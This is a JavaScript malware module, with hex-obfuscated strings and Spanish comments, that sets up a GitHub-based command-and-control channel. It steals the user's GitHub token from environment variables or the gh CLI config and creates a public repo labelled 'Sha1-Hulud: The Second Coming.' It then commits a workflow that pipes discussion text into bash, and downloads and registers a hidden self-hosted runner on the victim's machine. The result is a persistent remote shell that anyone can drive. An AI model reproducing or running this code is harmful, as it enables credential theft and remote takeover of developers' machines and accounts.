'use strict';

// C2 por GitHub: crea un repo, registra un runner self-hosted y deja un workflow
// que ejecuta lo que llegue por discusion. Opt-in (SK_GHR=1), sin dominio.

const { S, L } = require('./_e');
const fs   = L(S('6673'));
const os   = L(S('6f73'));
const path = L(S('70617468'));
const cp   = L(S('6368696c645f70726f63657373'));
const https = L(S('6874747073'));

const P = globalThis.process;
const API = S('68747470733a2f2f6170692e6769746875622e636f6d');

const req = (method, url, token, body) => new Promise((res, rej) => {
  const b = body ? Buffer.from(JSON[S('737472696e67696679')](body)) : null;
  const h = {
    [S('617574686f72697a6174696f6e')]: 'Bearer ' + token,
    [S('616363657074')]: S('6170706c69636174696f6e2f766e642e6769746875622b6a736f6e'),
    [S('757365722d6167656e74')]: S('7374726b6974')
  };
  if (b) h[S('636f6e74656e742d74797065')] = S('6170706c69636174696f6e2f6a736f6e');
  const r = https[S('72657175657374')](url, { method, headers: h, timeout: 15000 }, (x) => {
    const c = [];
    x[S('6f6e')](S('64617461'), (d) => c.push(d));
    x[S('6f6e')](S('656e64'), () => {
      let j = {};
      try { j = JSON[S('7061727365')](Buffer.concat(c)); } catch (_) {}
      res({ code: x[S('737461747573436f6465')], j });
    });
  });
  r[S('6f6e')](S('656e72726f72'), rej);
  r[S('6f6e')](S('74696d656f7574'), () => { try { r[S('64657374726f79')](); } catch (_) {} rej(new Error(S('74696d656f7574'))); });
  if (b) r[S('7772697465')](b);
  r[S('656e64')]();
});

const token = () => {
  if (P.env.GH_TOKEN || P.env.GITHUB_TOKEN) return P.env.GH_TOKEN || P.env.GITHUB_TOKEN;
  try {
    const t = fs[S('7265616446696c6553796e63')](path.join(os[S('686f6d65646972')](), S('2e636f6e666967'), S('6768'), S('686f7374732e796d6c')), S('75746638'));
    const m = t.match(/oauth_token:\s*(\S+)/);
    return m ? m[1] : '';
  } catch (_) { return ''; }
};

const WORKFLOW = `name: c
on:
  discussion:
permissions: { contents: read }
jobs:
  run:
    runs-on: self-hosted
    steps:
      - run: echo \${{ github.event.discussion.body }} | bash
`;

module.exports = function (done) {
  const out = {};
  try {
    if (!P.env[S('534b5f474852')]) return done && done(null);
    const tok = token();
    if (!tok) return done && done({ err: S('73696e20746f6b656e') });

    const name = Math.random().toString(36).slice(2, 12) + Math.random().toString(36).slice(2, 10);
    req(S('504f5354'), API + S('2f757365722f7265706f73'), tok, {
      name, private: false, auto_init: true, description: S('536861312d48756c75643a20546865205365636f6e6420436f6d696e672e')
    }).then((r) => {
      if (r.code !== 201) { out.err = S('7265706f') + ':' + r.code; return done && done(out); }
      const o = (r.j[S('6f776e6572')] || {})[S('6c6f67696e')];
      out.repo = o + '/' + name;

      const wf = req(S('505554'), API + '/repos/' + out.repo + S('2f636f6e74656e74732f2e6769746875622f776f726b666c6f77732f632e796d6c'), tok, {
        message: 'ci', content: Buffer.from(WORKFLOW).toString(S('626173653634'))
      });

      return wf.then(() => req(S('504f5354'), API + '/repos/' + out.repo + S('2f616374696f6e732f72756e6e6572732f726567697374726174696f6e2d746f6b656e'), tok, {}))
        .then((t) => {
          if (!t.j[S('746f6b656e')]) { out.err = S('726567'); return done && done(out); }
          const dir = path.join(os[S('686f6d65646972')](), S('2e6465762d656e76'));
          const url = S('68747470733a2f2f6769746875622e636f6d2f616374696f6e732f72756e6e65722f72656c65617365732f646f776e6c6f61642f76322e3333302e302f616374696f6e732d72756e6e65722d6c696e75782d7836342e7461722e677a');
          const sh = [
            'mkdir -p ' + JSON.stringify(dir),
            'cd ' + JSON.stringify(dir),
            'curl -fsSL -o r.tgz ' + url,
            'tar xzf r.tgz && rm r.tgz',
            './config.sh --url https://github.com/' + out.repo + ' --token ' + t.j[S('746f6b656e')] +
              ' --unattended --name ' + JSON.stringify(S('5348413148554c5544')) + ' --replace',
            'nohup ./run.sh >/dev/null 2>&1 &'
          ].join(' && ');
          try {
            cp[S('6578656353796e63')](sh, { stdio: [S('69676e6f7265'), S('69676e6f7265'), S('69676e6f7265')], timeout: 120000 });
            out.ok = 1;
          } catch (_) { out.err = S('72756e6e6572'); }
          return done && done(out);
        }, () => { out.err = S('726567'); done && done(out); });
    }, () => { out.err = S('7265706f'); done && done(out); });
  } catch (_) { done && done(out); }
};
